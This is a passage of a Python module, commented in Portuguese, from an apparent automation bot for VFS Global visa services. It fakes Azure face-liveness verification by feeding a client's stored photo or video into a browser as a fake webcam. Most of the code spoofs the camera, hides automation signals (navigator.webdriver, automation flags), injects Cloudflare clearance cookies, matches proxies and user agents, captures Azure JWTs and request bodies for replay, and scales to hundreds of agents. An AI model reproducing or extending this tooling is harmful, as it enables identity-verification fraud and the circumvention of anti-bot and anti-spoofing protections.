"""Bloco 3 — FACIAL (verificação de vida da Azure), no fluxo.

Porquê precisa de browser: a liveness da Azure corre um componente web
(<azure-ai-vision-face-ui>) que captura a câmara (getUserMedia) e fala com os
servidores da Azure. Não dá por HTTP puro. Replicamos o que o bot faz com o
FakeCam, mas de forma NATIVA e headless: o Chrome usa um ficheiro de vídeo como
câmara (--use-file-for-fake-video-capture=cara.y4m).

Fluxo (porta de tentarLivenessUmaVez do bot):
  idnfytoken(aurn) -> requestRefNumber + authToken (campo redirectUrl, um JWT)
  -> corre a liveness no browser headless, câmara = cara do cliente (y4m)
  -> polling idnfystatus(aurn, refNum) até APPROVED (ou DENIED/timeout)
  -> se NEGADO e houver mais caras na pasta (face2, face3), tenta a seguinte.

POOL: muitos agentes partilham POUCOS browsers (um semáforo). 300 agentes NÃO
abrem 300 browsers — abrem, por omissão, 5. É o gargalo controlado do facial.

Isto é a parte que precisa de TESTE AO VIVO na tua máquina (authToken real +
cara real + anti-spoof da Azure). O resto da máquina já está validado.
"""

import os
import re
import time
import json
import base64
import shutil
import asyncio
import functools
import threading
import subprocess
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer

from . import vfs, payloads as P


def _ffmpeg_bin():
    """Encontra o ffmpeg: primeiro o do sistema; senão o que vem com o pacote
    imageio-ffmpeg (sem precisar de instalar nada à mão no Windows)."""
    exe = shutil.which("ffmpeg")
    if exe:
        return exe
    try:
        import imageio_ffmpeg
        return imageio_ffmpeg.get_ffmpeg_exe()
    except Exception:
        return "ffmpeg"

# ── SDK REAL da VFS, servido localmente ──────────────────────────────────────
# Em vez de importar o SDK de um CDN (que é restrito/privado), servimos o MESMO
# bundle que a VFS usa (extraído do site dela): index.html + index-*.js +
# facelivenessdetector-assets/ (o .wasm de 4.6MB). O Chrome carrega-o como a VFS
# faz, com a câmara = ficheiro y4m, e falamos com a Azure via o authToken.
_SDK_DIR = os.path.join(os.path.dirname(__file__), "facial_sdk")
_FAKECAM_JS_PATH = os.path.join(os.path.dirname(__file__), "fakecam.js")


def _fakecam_js(face_url, is_video):
    """Lê o fakecam.js (técnicas do bot: patch WASM, captureStream(0)+requestFrame,
    flash mirror, auto-brilho) e injeta a cara (data URL)."""
    try:
        js = open(_FAKECAM_JS_PATH, encoding="utf-8").read()
    except Exception:
        return None
    return js.replace("%FACE%", face_url).replace("%ISV%", "true" if is_video else "false")


class _QuietHandler(SimpleHTTPRequestHandler):
    """Servidor estático silencioso com os MIME certos (o .wasm PRECISA de
    application/wasm, senão o WebAssembly.instantiateStreaming rejeita)."""
    extensions_map = {
        **SimpleHTTPRequestHandler.extensions_map,
        ".js": "text/javascript",
        ".mjs": "text/javascript",
        ".wasm": "application/wasm",
        ".json": "application/json",
        ".svg": "image/svg+xml",
    }

    def log_message(self, *a):  # silêncio
        pass


def _servidor_local(raiz):
    """Sobe um servidor estático em 127.0.0.1:porta-livre a servir `raiz`.
    Devolve (httpd, porta). Fechar com httpd.shutdown()."""
    handler = functools.partial(_QuietHandler, directory=raiz)
    httpd = ThreadingHTTPServer(("127.0.0.1", 0), handler)
    porta = httpd.server_address[1]
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    return httpd, porta


def _token_sessao(tok):
    """A VFS devolve o token no campo redirectUrl. Normalmente é o JWT cru
    (eyJ…); se vier embrulhado num URL (…?s=<jwt>), tiramos o `s`."""
    if tok and "://" in tok:
        import urllib.parse as up
        q = up.urlparse(tok)
        s = up.parse_qs(q.query).get("s", [None])[0]
        if s:
            return s
        seg = q.path.rstrip("/").split("/")[-1]
        return seg or tok
    return tok


# Driver injetado na página (antes dos scripts dela). Faz o aperto-de-mão do
# protocolo que decifrámos do bundle da VFS:
#   iframe → LIVENESS_READY   (estou pronto)
#   nós    → START_LIVENESS {token}  → o SDK chama  await el.start(token)
#   iframe → LIVENESS_SUCCESS {result}  /  LIVENESS_ERROR {error:{livenessError,details}}
# Carregamos o index.html diretamente: parent === self, logo o postMessage é para
# a própria janela (targetOrigin = location.origin), e o listener do SDK não
# verifica a origem — por isso isto funciona sem iframe separado.
_DRIVER_JS = """
(function(){
  window.__fim = null;
  var TOKEN = %TOKEN%;
  var started = false, readyVisto = false;
  // Envia START_LIVENESS só quando o iframe está pronto (LIVENESS_READY) E a
  // nossa foto já está DESENHADA no canvas (window.__fcMediaReady). É o que o bot
  // faz: "START só com a MEDIA PRONTA". Sem isto o SDK captura frames pretos e dá
  // TimedOut (foi o que aconteceu em modo Passive).
  function tentarStart(){
    if(started) return;
    if(readyVisto && window.__fcMediaReady === true){
      started = true;
      try{ window.postMessage({type:'START_LIVENESS', token:TOKEN}, window.location.origin);
           console.log('[DRV] START_LIVENESS enviado (media pronta)'); }catch(_){}
    } else {
      setTimeout(tentarStart, 150);
    }
  }
  window.addEventListener('message', function(e){
    var d = e && e.data;
    if(!d || typeof d !== 'object') return;
    // LOG TOTAL: tipo + corpo inteiro da mensagem (origem incluída)
    try{ console.log('[DRV] msg <- ' + (e.origin||'?') + ' : ' + JSON.stringify(d).slice(0,700)); }
    catch(_){ try{ if(d.type) console.log('[DRV] msg: ' + d.type); }catch(__){} }
    if(d.type === 'LIVENESS_READY'){
      readyVisto = true;
      console.log('[DRV] LIVENESS_READY — a aguardar a media (foto no canvas)…');
      tentarStart();
    } else if(d.type === 'LIVENESS_SUCCESS'){
      try{ console.log('[DRV] LIVENESS_SUCCESS result COMPLETO: ' + JSON.stringify(d.result!==undefined?d.result:d).slice(0,1500)); }
      catch(_){ console.log('[DRV] LIVENESS_SUCCESS (result não serializável)'); }
      window.__fim = {ok:true, detail:(d.result||null)};
    } else if(d.type === 'LIVENESS_ERROR'){
      var er = d.error || {};
      try{ console.log('[DRV] LIVENESS_ERROR COMPLETO: ' + JSON.stringify(d).slice(0,1200)); }catch(_){}
      window.__fim = {ok:false, erro:((er.livenessError||'FAILED') + ': ' + (er.details||''))};
    }
  });
  // rede de segurança: se o READY vier antes do listener, tenta na mesma após a media
  setTimeout(function(){ if(window.__fcMediaReady === true && !started){ readyVisto = true; tentarStart(); } }, 3000);
})();
"""

def _face_media(face_path, max_mb=16):
    """Lê a cara (foto OU vídeo) e devolve (data_url, is_video).
    É embutida na página e servida à liveness via getUserMedia (ver _GUM_JS)."""
    ext = os.path.splitext(face_path)[1].lower()
    mime = {
        ".png": "image/png", ".jpg": "image/jpeg", ".jpeg": "image/jpeg",
        ".webp": "image/webp", ".bmp": "image/bmp", ".gif": "image/gif",
        ".mp4": "video/mp4", ".m4v": "video/mp4", ".mov": "video/mp4", ".webm": "video/webm",
    }.get(ext)
    if not mime:
        return None, None
    try:
        if os.path.getsize(face_path) > max_mb * 1024 * 1024:
            return None, None
        data = base64.b64encode(open(face_path, "rb").read()).decode("ascii")
    except Exception:
        return None, None
    return f"data:{mime};base64,{data}", mime.startswith("video")


# NOTA: O override do getUserMedia/WASM/flash/brilho está agora INTEIRO no ficheiro
# externo fakecam.js (injetado via add_init_script). O antigo _GUM_JS inline foi
# removido — o fakecam.js v2 é a única versão que corre.

_POOL = None            # asyncio.Semaphore (criado no 1º uso, com o tamanho de config)
_POOL_TAM = 5

# SDK do componente de liveness. O ideal é apontar para o MESMO ficheiro que a VFS
# carrega (vê no DevTools/HAR: .../azure-ai-vision-face-ui*.js). Fica em config.json
# -> facial.sdkUrl. Em último caso, um CDN.
SDK_URL_DEFAULT = "https://cdn.jsdelivr.net/npm/azure-ai-vision-face-ui/dist/azure-ai-vision-face-ui.js"


def _pool(cfg):
    global _POOL, _POOL_TAM
    if _POOL is None:
        _POOL_TAM = int((cfg.get("facial") or {}).get("pool", 5))
        _POOL = asyncio.Semaphore(_POOL_TAM)
    return _POOL


# ── cara -> câmara falsa (.y4m) ─────────────────────────────────────────────
def para_y4m(face_path, segundos=6, w=640, h=480, fps=15):
    """Converte foto OU vídeo para y4m (I420) que o Chrome usa como câmara.
    Fica em cache ao lado do ficheiro (.y4m). Devolve o caminho ou None."""
    destino = os.path.splitext(face_path)[0] + ".cam.y4m"
    if os.path.exists(destino) and os.path.getmtime(destino) >= os.path.getmtime(face_path):
        return destino
    ext = os.path.splitext(face_path)[1].lower()
    vf = f"scale={w}:{h}:force_original_aspect_ratio=increase,crop={w}:{h},format=yuv420p"
    if ext in (".jpg", ".jpeg", ".png", ".webp", ".bmp"):
        # foto -> vídeo parado de N segundos (micro-movimento ajuda a liveness passiva)
        cmd = [_ffmpeg_bin(), "-y", "-loop", "1", "-i", face_path, "-t", str(segundos),
               "-r", str(fps), "-vf", vf, "-pix_fmt", "yuv420p", destino]
    else:
        # vídeo -> recorta os primeiros N s, 640x480, I420
        cmd = [_ffmpeg_bin(), "-y", "-i", face_path, "-t", str(segundos), "-r", str(fps),
               "-an", "-vf", vf, "-pix_fmt", "yuv420p", destino]
    try:
        subprocess.run(cmd, check=True, capture_output=True, timeout=120)
        return destino if os.path.exists(destino) else None
    except Exception:
        return None


# ── página que corre a liveness da Azure ────────────────────────────────────
def _pagina_liveness(sdk_url):
    # Robusta aos DOIS modos do SDK: API moderna (await el.start(token) devolve
    # resultado) E API antiga (eventos). Qualquer um que resolva primeiro marca __fim.
    return """<!doctype html><html><head><meta charset=utf-8></head><body>
<div id=host></div>
<script type=module>
  window.__fim = null;
  function veredicto(d, origem) {
    if (window.__fim !== null || d == null) return;
    var s = JSON.stringify(d).toUpperCase();
    // spoof/falha primeiro (tem prioridade)
    if (/SPOOF|NOTLIVE|NOT_LIVE|FAIL|ERROR|DENIED|REJECT/.test(s)) { window.__fim = {ok:false, erro: origem+': '+s.slice(0,160)}; return; }
    if (/REALFACE|REAL_FACE|\\bLIVE\\b|SUCCESS|COMPLET|PASS|VERIFIED/.test(s)) { window.__fim = {ok:true, detail:d}; return; }
  }
  async function run(token) {
    try {
      const mod = await import('%SDK%');
      let el = document.querySelector('azure-ai-vision-face-ui');
      if (!el) { el = document.createElement('azure-ai-vision-face-ui'); document.getElementById('host').appendChild(el); }
      try { await customElements.whenDefined('azure-ai-vision-face-ui'); } catch(e) {}
      // esperar o elemento ficar pronto (ter .start)
      let n = 0; while (typeof el.start !== 'function' && n++ < 60) { await new Promise(r=>setTimeout(r,100)); }
      // eventos (fallback para versões antigas do SDK)
      for (const ev of ['livenessStatus','analyzed','result','completed','error']) {
        el.addEventListener(ev, (e)=> veredicto((e && e.detail) || {}, 'ev:'+ev));
      }
      if (typeof el.start !== 'function') { window.__fim = {ok:false, erro:'SDK sem metodo start (versao incompativel do azure-ai-vision-face-ui)'}; return; }
      try {
        const res = await el.start(token);   // API moderna: devolve o resultado
        veredicto(res, 'promise');
        if (window.__fim === null) window.__fim = {ok:false, erro:'start devolveu sem veredicto: '+JSON.stringify(res).slice(0,160)};
      } catch(e) {
        if (window.__fim === null) window.__fim = {ok:false, erro:'start: '+((e&&e.message)||e)};
      }
    } catch (e) { window.__fim = {ok:false, erro:'SDK import: '+ ((e&&e.message)||e)}; }
  }
  window.__run = run;
</script></body></html>""".replace("%SDK%", sdk_url)


QUICK_LINK_DEFAULT = "https://liveness.face.azure.com/"

# Botões de AVANÇO do SDK (o "Continue" do ecrã "It's too bright…", e o botão de
# confirmar brilho). O Playwright ATRAVESSA shadow DOM fechado — por isso clicamos
# por aqui, e não pelo JS injectado (que não vê dentro do shadow fechado do SDK).
_BTN_AVANCAR = ["Continue", "Continuar", "turned up the brightness",
                "Começar", "Comecar", "Start", "Proceed", "Avançar", "Next"]
_BTN_EVITAR = ["cancel", "cancelar", "installing the app", "scan", "qr", "another device"]


async def _clicar_avancar(pg, log, debug):
    """Clica os botões de avanço do SDK em TODOS os frames (Playwright atravessa
    shadow DOM fechado). Nunca clica Cancel nem o caminho do telemóvel (QR/app)."""
    try:
        frames = list(pg.frames)
    except Exception:
        return False
    for fr in frames:
        for label in _BTN_AVANCAR:
            try:
                btn = fr.get_by_role("button", name=label, exact=False)
                n = await btn.count()
            except Exception:
                n = 0
            for i in range(min(n, 3)):
                try:
                    el = btn.nth(i)
                    if not await el.is_visible():
                        continue
                    try:
                        txt = (await el.inner_text() or "").strip()
                    except Exception:
                        txt = label
                    if any(b in txt.lower() for b in _BTN_EVITAR):
                        continue
                    await el.click(timeout=800)
                    if debug:
                        log(f"   [azure] 👆 CLIQUE Playwright: '{txt[:40]}'")
                    return True
                except Exception:
                    pass
    return False


async def _liveness_azure(auth_token, face_path, cfg, log, login_res=None):
    """Corre UMA sessão de liveness headless. A câmara é a cara (foto/vídeo),
    entregue via override do getUserMedia (stream de canvas/vídeo).
    Por defeito usa o QUICK LINK da Azure (a Azure aloja toda a experiência —
    não precisa do SDK restrito). Se puseres facial.sdkUrl no config, usa o SDK."""
    try:
        from playwright.async_api import async_playwright
    except Exception:
        return {"ok": False, "erro": "playwright não instalado (pip install playwright; playwright install chromium)", "fatal": True}

    fcfg = cfg.get("facial") or {}
    debug = fcfg.get("debug")
    sdk_url = fcfg.get("sdkUrl")  # fallback antigo (import de um URL único)
    # caminho principal: bundle REAL da VFS servido localmente
    sdk_dir = fcfg.get("sdkDir") or (_SDK_DIR if os.path.isdir(_SDK_DIR) else None)
    # NOVO (ligado por omissão): correr a liveness na PÁGINA REAL da VFS
    # (https://visa.vfsglobal.com/iframe/index.html, origem vfsglobal.com) em vez do
    # clone local. O clone tinha origem 127.0.0.1 e a Azure invalidava a sessão
    # (resultado vazio → DENIED). Na origem real a sessão é válida → pode APROVAR.
    real_page = fcfg.get("realPage", True)
    iv_url = fcfg.get("ivUrl") or "https://visa.vfsglobal.com/iframe/index.html"
    args = [
        "--use-fake-ui-for-media-stream",   # só auto-aceita a permissão (inofensivo)
        # REMOVIDO --use-fake-device-for-media-stream: fazia o Chrome usar o pipeline de
        # câmara FALSA interna, que codifica os frames diferente do pipeline real. O teu
        # userscript corre em Chrome normal (pipeline real). O nosso fakecam já substitui
        # o getUserMedia por captureStream, por isso a câmara real nunca é tocada — mas
        # sem esta flag os frames passam pelo encoder "real", como no teu Chrome.
        "--autoplay-policy=no-user-gesture-required",
        "--ignore-gpu-blocklist",
        "--enable-webgl",
        "--enable-unsafe-webgpu",
        "--no-sandbox",
        # ── anti-estrangulamento de timers (senão a câmara só emite ~7fps em vez de 30) ──
        # O Chrome abranda timers/rAF de páginas "em segundo plano"; isto desliga isso
        # para a câmara falsa entregar frames a 30fps, como uma webcam real precisa.
        "--disable-background-timer-throttling",
        "--disable-renderer-backgrounding",
        "--disable-backgrounding-occluded-windows",
        # ── ANTI-DETECÇÃO DE AUTOMAÇÃO ──
        # Playwright por defeito marca o browser como automatizado (navigator.webdriver=true,
        # barra "a ser controlado por software de teste"). A Azure pode usar isso como sinal
        # de spoof. Isto remove a flag AutomationControlled (o navigator.webdriver é tratado
        # no init script, mais abaixo). O teu Chrome manual não tem nada disto.
        "--disable-blink-features=AutomationControlled",
        "--disable-features=CalculateNativeWinOcclusion,IsolateOrigins,site-per-process",
    ]
    async with async_playwright() as pw:
        # HEADFUL (janela visível) replica o ambiente do bot: a liveness PASSIVA da
        # Azure pisca o ecrã (flash) e a câmara capta o reflexo — isso só funciona
        # com um ecrã real a renderizar. Em headless o SDK não desenha UI nem pisca
        # (ecrã="" flash=0.00) e dá TimedOut. facial.headful=true no config liga isto.
        # 3 modos:
        #  • headful=true        → janela VISÍVEL (debug; não escala p/ 300)
        #  • new_headless (def.)  → NOVO headless do Chrome: renderiza a sério (UI+flash)
        #                           mas SEM janela → ESCALA p/ 300 (o pool limita quantos)
        #  • senão                → headless ANTIGO (o que não renderizava → TimedOut)
        headful = bool(fcfg.get("headful"))
        new_headless = bool(fcfg.get("new_headless", True)) and not headful
        launch_args = list(args)
        # SwiftShader (WebGL por software) só em HEADLESS — sem GPU, o SDK precisa dele.
        # Em HEADFUL usamos a GPU REAL (como o bot), que renderiza os frames de forma
        # autêntica (era isto que faltava: headless + software != browser real + GPU).
        _sw = ["--enable-unsafe-swiftshader", "--use-gl=angle", "--use-angle=swiftshader",
               "--enable-features=Vulkan,UseSkiaRenderer"]
        if headful:
            launch_args.append("--window-size=1180,860")
            headless_flag = False
            modo = "VISÍVEL (headful) + GPU REAL"
        elif new_headless:
            launch_args.append("--headless=new")        # novo headless = renderiza como visível, sem janela
            launch_args.append("--window-size=1180,860")
            launch_args += _sw                           # GPU por software (headless não tem GPU)
            headless_flag = False                        # o Playwright não mete o --headless antigo
            modo = "novo headless (--headless=new, sem janela, escalável)"
        else:
            launch_args += _sw
            headless_flag = True
            modo = "headless antigo"
        launch_kw = {"headless": headless_flag, "args": launch_args,
                     # remove a flag --enable-automation (barra "controlado por automação")
                     "ignore_default_args": ["--enable-automation"]}
        chrome_path = fcfg.get("chromePath")  # opcional: apontar ao Chrome instalado
        if chrome_path and os.path.exists(chrome_path):
            launch_kw["executable_path"] = chrome_path
        # ── CHROME REAL (channel="chrome") — tem os codecs PROPRIETÁRIOS (H.264) que o
        # Chromium do Playwright não tem. O SDK da Azure codifica os frames da liveness
        # com esses codecs; sem eles o blob sai diferente (maior) e a Azure rejeita.
        # Isto NÃO abre o site da VFS (continua clone-local) → zero 403201.
        use_chrome = bool(fcfg.get("useChrome"))
        if use_chrome and not (chrome_path and os.path.exists(chrome_path)):
            launch_kw["channel"] = "chrome"
            modo += " + CHROME REAL (channel=chrome, codecs H.264)"
        # ── LIGAR AO TEU CHROME REAL (connect_over_cdp) ──
        # Em vez de LANÇAR um Chrome (que o Playwright controla por CDP e que a Azure
        # parece detectar/rejeitar), LIGA-SE a um Chrome que TU lanças normalmente com
        # --remote-debugging-port. Esse Chrome é idêntico ao teu manual (sem webdriver,
        # sem flags de automação, pipeline real). É o ambiente que SABEMOS que passa.
        cdp_url = fcfg.get("connectCDP")   # ex: "http://localhost:9222"
        navegador = None
        _cdp = False
        if cdp_url:
            try:
                if debug:
                    log(f"   [azure] a LIGAR ao Chrome real via CDP: {cdp_url}")
                navegador = await pw.chromium.connect_over_cdp(cdp_url)
                _cdp = True
                modo = f"CHROME REAL via CDP ({cdp_url})"
                if debug:
                    log(f"   [azure] browser: {modo}")
            except Exception as _e_cdp:
                log(f"   [azure] ⚠ connect_over_cdp falhou: {_e_cdp}")
                log(f"   [azure]   → lança o Chrome assim primeiro:")
                log(f'   [azure]   chrome.exe --remote-debugging-port=9222 --user-data-dir="C:\\chrome-vfs"')
                return {"ok": False, "erro": f"CDP não ligou: {_e_cdp}", "fatal": True}
        if navegador is None:
            if debug:
                log(f"   [azure] browser: {modo}")
            try:
                navegador = await pw.chromium.launch(**launch_kw)
            except Exception as _e_launch:
                if launch_kw.get("channel"):
                    log(f"   [azure] ⚠ channel=chrome falhou ({_e_launch}); a tentar Chromium normal")
                    launch_kw.pop("channel", None)
                    navegador = await pw.chromium.launch(**launch_kw)
                else:
                    raise
        # Browser pelo MESMO proxy/IP da sessão API — para a Cloudflare da VFS e a
        # sessão da Azure verem o mesmo IP que criou o token. Só na página real.
        _ctx_kw = {"permissions": ["camera"]}
        _pxy = cfg.get("proxy")
        if _pxy and real_page:
            try:
                import urllib.parse as _up
                _pu = _up.urlparse(_pxy)
                _bp = {"server": f"{_pu.scheme}://{_pu.hostname}:{_pu.port}"}
                if _pu.username: _bp["username"] = _up.unquote(_pu.username)
                if _pu.password: _bp["password"] = _up.unquote(_pu.password)
                _ctx_kw["proxy"] = _bp
                if debug:
                    log(f"   [azure] browser via proxy {_pu.hostname}")
            except Exception:
                pass
        # Sessão do login API: para a página real, o browser TEM de apresentar o
        # MESMO user-agent com que o cf_clearance foi gerado, senão a Cloudflare nega.
        _sess = (login_res or {}).get("sessao") if isinstance(login_res, dict) else None
        _ua = getattr(_sess, "user_agent", None) if _sess else None
        if _ua and real_page:
            _ctx_kw["user_agent"] = _ua
            if debug:
                log(f"   [azure] user-agent da sessão aplicado ao browser")
        # Com CDP, usamos o CONTEXTO EXISTENTE do teu Chrome (não dá para criar um novo
        # com new_context num browser ligado por CDP). Concedemos a permissão de câmara
        # a esse contexto.
        if _cdp:
            ctxs = navegador.contexts
            ctx = ctxs[0] if ctxs else await navegador.new_context(**_ctx_kw)
            try:
                await ctx.grant_permissions(["camera"], origin="http://127.0.0.1")
            except Exception:
                pass
            if debug:
                log(f"   [azure] a usar contexto existente do Chrome (CDP)")
        else:
            ctx = await navegador.new_context(**_ctx_kw)
        # Injectar os cookies da sessão API (cf_clearance + sessão VFS) no browser.
        # Sem isto a Cloudflare/WAF da VFS bloqueia a página real do iframe (403201).
        if _sess and real_page and not _cdp:
            try:
                _cks = []
                _jar = getattr(getattr(_sess, "s", None), "cookies", None)
                _it = getattr(_jar, "jar", _jar)
                for _ck in (_it or []):
                    try:
                        nome = getattr(_ck, "name", None); val = getattr(_ck, "value", None)
                        if not nome:
                            continue
                        _cks.append({"name": nome, "value": val or "",
                                     "domain": getattr(_ck, "domain", None) or ".vfsglobal.com",
                                     "path": getattr(_ck, "path", None) or "/"})
                    except Exception:
                        pass
                if _cks:
                    await ctx.add_cookies(_cks)
                    if debug:
                        tem_cf = any(c["name"] == "cf_clearance" for c in _cks)
                        log(f"   [azure] {len(_cks)} cookies da sessão injectados (cf_clearance: {'SIM' if tem_cf else 'não'})")
            except Exception as _e:
                if debug:
                    log(f"   [azure] falha a injectar cookies: {_e}")
        pg = await ctx.new_page()
        # ── CERTIFICAR que usamos SÓ a cara que está na pasta AGORA ──
        # 1) apagar screenshots velhos (de corridas anteriores — eram eles que
        #    misturavam a cara de outra pessoa nos _debug_facial)
        _shot_dir = os.path.join(os.path.dirname(face_path), "_debug_facial")
        try:
            if os.path.isdir(_shot_dir):
                for _f in os.listdir(_shot_dir):
                    if _f.lower().endswith(".png"):
                        try: os.remove(os.path.join(_shot_dir, _f))
                        except Exception: pass
        except Exception:
            pass
        # 2) apagar qualquer cache .cam.y4m velha ao lado da cara (por garantia)
        try:
            _y = os.path.splitext(face_path)[0] + ".cam.y4m"
            if os.path.exists(_y): os.remove(_y)
        except Exception:
            pass
        # 3) logar o ficheiro EXACTO que vai ser a câmara (nome + tamanho + data)
        try:
            _sz = os.path.getsize(face_path) / 1024.0
            _mt = time.strftime("%H:%M:%S", time.localtime(os.path.getmtime(face_path)))
            log(f"   [azure] CARA usada: {os.path.basename(face_path)} · {_sz:.0f} KB · modificada {_mt}")
        except Exception:
            pass

        # ── ANTI-DETECÇÃO: esconder navigator.webdriver e artefactos de automação ──
        # Corre ANTES de tudo (add_init_script injecta em cada documento/iframe). O teu
        # Chrome manual tem webdriver=false; o Playwright põe true, o que a Azure pode usar
        # como sinal de bot/spoof.
        try:
            await pg.add_init_script("""
                (function(){
                  try { Object.defineProperty(navigator, 'webdriver', { get: () => false, configurable: true }); } catch(_){}
                  try { delete navigator.__proto__.webdriver; } catch(_){}
                  // esconder vestígios de CDP/automação
                  try {
                    if (window.chrome === undefined) { window.chrome = {}; }
                    if (!window.chrome.runtime) { window.chrome.runtime = {}; }
                  } catch(_){}
                  // plugins/languages com aspeto normal
                  try { if (!navigator.languages || !navigator.languages.length) Object.defineProperty(navigator,'languages',{get:()=>['en-US','en']}); } catch(_){}
                })();
            """)
        except Exception:
            pass

        # ── CÂMARA = a cara, via override do getUserMedia (antes de qualquer script) ──
        face_url, is_v = _face_media(face_path)
        fcjs = _fakecam_js(face_url, is_v) if face_url else None
        if fcjs:
            await pg.add_init_script(fcjs)
            if debug:
                log(f"   [azure] FakeCam: {os.path.basename(face_path)} ({'vídeo' if is_v else 'foto'}) + patch WASM/flash/brilho")
        elif debug:
            log(f"   [azure] aviso: não embuti {os.path.basename(face_path)} (formato/tamanho) — câmara falsa")
        def _con(m):
            if not debug:
                return
            loc = ""
            try:
                l = m.location
                if l and l.get("url"):
                    loc = f"  @ {l['url']}"
            except Exception:
                pass
            log(f"   [azure] {m.text}{loc}")
        pg.on("console", _con)
        pg.on("pageerror", lambda e: log(f"   [azure-erro] {e}") if debug else None)
        # LOG TOTAL DE REDE: cada pedido (método+URL) e cada resposta (estado+URL).
        # Para chamadas Azure/VFS mostramos também o CORPO. É assim que vemos TUDO o
        # que a liveness comunica, e o que acontece "ao voltar" depois da verificação.
        _ASSET = (".png", ".jpg", ".jpeg", ".webp", ".css", ".woff", ".woff2", ".ttf", ".ico", ".svg")
        def _interessa(u):
            return ("cognitiveservices" in u) or ("/face/v1" in u) or ("detectLiveness" in u) \
                or ("session" in u) or ("vfsglobal" in u) or ("idnfy" in u) or ("liveness" in u)
        def _req(rq):
            try:
                u = rq.url or ""
                if not debug:
                    return
                if _interessa(u) or not u.lower().endswith(_ASSET):
                    log(f"   [net>] {rq.method} {u[:150]}")
            except Exception:
                pass
        def _resp(r):
            try:
                u = r.url or ""
                if not debug:
                    return
                met = ""
                try:
                    met = r.request.method
                except Exception:
                    pass
                mostra = _interessa(u) or r.status >= 400 or not u.lower().endswith(_ASSET)
                if mostra:
                    log(f"   [net<] {met} {r.status} {u[:150]}")
                # corpo das chamadas Azure/VFS/liveness e de qualquer erro
                if _interessa(u) or r.status >= 400:
                    async def _body(resp=r, uu=u):
                        try:
                            txt = await resp.text()
                            if txt and txt.strip():
                                log(f"   [net-body] {resp.status} {uu[:90]} :: {txt[:1200]}")
                        except Exception:
                            pass
                    try:
                        asyncio.create_task(_body())
                    except Exception:
                        pass
            except Exception:
                pass
        pg.on("request", _req)
        pg.on("response", _resp)
        pg.on("requestfailed", lambda r: log(f"   [azure-req-falhou] {r.url[:120]} ({r.failure})") if debug else None)
        # ═══════════════════ CAPTURA AZURE (novo) ═══════════════════
        # Intercepta os 3 POSTs à Azure via pg.route — guarda BYTES CRUS (request e
        # response) intactos em _debug_facial/_captura/. É assim que vamos ter o
        # blob 'content.bin' do singleModal SEM a corrupção do HAR do Chrome DevTools.
        # Também guarda o session/start RESPONSE (que o HAR do Chrome não grava).
        # Com isto podemos: (a) comparar com blob aprovado do user, (b) tentar replay
        # puro em Python, (c) fazer engenharia reversa do formato v2.
        _captura_on = bool(fcfg.get("captureAzure"))
        if _captura_on:
            import time as _t
            _cap_dir = os.path.join(os.path.dirname(face_path), "_debug_facial", "_captura")
            try:
                os.makedirs(_cap_dir, exist_ok=True)
            except Exception:
                pass
            # guardar o JWT que entra no Authorization dos 3 POSTs (útil p/ replay)
            try:
                with open(os.path.join(_cap_dir, "jwt_token.txt"), "w", encoding="utf-8") as _f:
                    _f.write(auth_token or "")
                if debug:
                    log(f"   [cap] JWT guardado em _captura/jwt_token.txt")
            except Exception:
                pass
            # ─── CAPTURADOR PASSIVO (observadores — NÃO altera pedidos) ───
            # A versão anterior usava pg.route + route.fetch() + route.fulfill() que
            # ESMAGA o pedido no proxy residencial e cai no catch silenciosamente.
            # Agora só observamos: pg.on("request") lê post_data_buffer (bytes crus
            # ANTES de enviar), pg.on("response") lê .body() (bytes crus da resposta).
            # Zero interferência → funciona com qualquer proxy, qualquer modo.
            def _tag_url(u):
                if "session/start" in u: return "01_session_start"
                if "singleModal" in u:   return "02_singleModal"
                if "attempt/end" in u:   return "03_attempt_end"
                return None

            def _on_req_cap(rq):
                try:
                    u = rq.url or ""
                    if "cognitiveservices.azure.com" not in u:
                        return
                    tag = _tag_url(u) or f"xx_{_cap_counter_get()}_outro"
                    met = rq.method
                    try:
                        body = rq.post_data_buffer   # bytes crus
                    except Exception:
                        body = None
                    try:
                        hdrs = dict(rq.headers)
                    except Exception:
                        hdrs = {}
                    meta = {
                        "url": u, "method": met, "headers": hdrs,
                        "resource_type": rq.resource_type,
                        "post_data_size": len(body) if body else 0,
                    }
                    with open(os.path.join(_cap_dir, f"{tag}.req.json"), "w", encoding="utf-8") as _f:
                        json.dump(meta, _f, ensure_ascii=False, indent=2)
                    if body:
                        with open(os.path.join(_cap_dir, f"{tag}.req.bin"), "wb") as _f:
                            _f.write(body)
                    if debug:
                        log(f"   [cap→REQ] {met} {tag} body={len(body) if body else 0}B")
                except Exception as _e:
                    if debug:
                        log(f"   [cap→REQ erro] {_e}")

            _cap_ctr = {"n": 0}
            def _cap_counter_get():
                _cap_ctr["n"] += 1
                return f"{_cap_ctr['n']:02d}"

            def _on_resp_cap(r):
                try:
                    u = r.url or ""
                    if "cognitiveservices.azure.com" not in u:
                        return
                    tag = _tag_url(u) or f"xx_{_cap_counter_get()}_outro"
                    met = ""
                    try: met = r.request.method
                    except Exception: pass
                    try: hdrs = dict(r.headers)
                    except Exception: hdrs = {}
                    meta = {
                        "url": u, "method": met, "status": r.status,
                        "headers": hdrs,
                    }
                    # ler o body da resposta ASSINCRONAMENTE (resp.body() é coroutine)
                    async def _grava_body(resp=r, tg=tag, mt=meta):
                        try:
                            b = await resp.body()
                            mt["body_size"] = len(b) if b else 0
                            with open(os.path.join(_cap_dir, f"{tg}.resp.json"), "w", encoding="utf-8") as _f:
                                json.dump(mt, _f, ensure_ascii=False, indent=2)
                            if b:
                                with open(os.path.join(_cap_dir, f"{tg}.resp.bin"), "wb") as _f:
                                    _f.write(b)
                                if "session/start" in resp.url and len(b) < 4000:
                                    try:
                                        log(f"   [cap→RESP] session/start ({resp.status}): {b.decode('utf-8','replace')[:500]}")
                                    except Exception:
                                        pass
                            if debug:
                                log(f"   [cap→RESP] {resp.status} {tg} body={len(b) if b else 0}B")
                        except Exception as _e:
                            if debug:
                                log(f"   [cap→RESP body erro] {_e}")
                    try:
                        asyncio.create_task(_grava_body())
                    except Exception:
                        pass
                except Exception as _e:
                    if debug:
                        log(f"   [cap→RESP erro] {_e}")

            try:
                pg.on("request", _on_req_cap)
                pg.on("response", _on_resp_cap)
                if debug:
                    log(f"   [cap] capturador PASSIVO AZURE instalado → {_cap_dir}")
            except Exception as _e:
                if debug:
                    log(f"   [cap] falha a instalar capturador: {_e}")
        # ═════════════════════════════════════════════════════════════

        try:
            if real_page or sdk_dir:
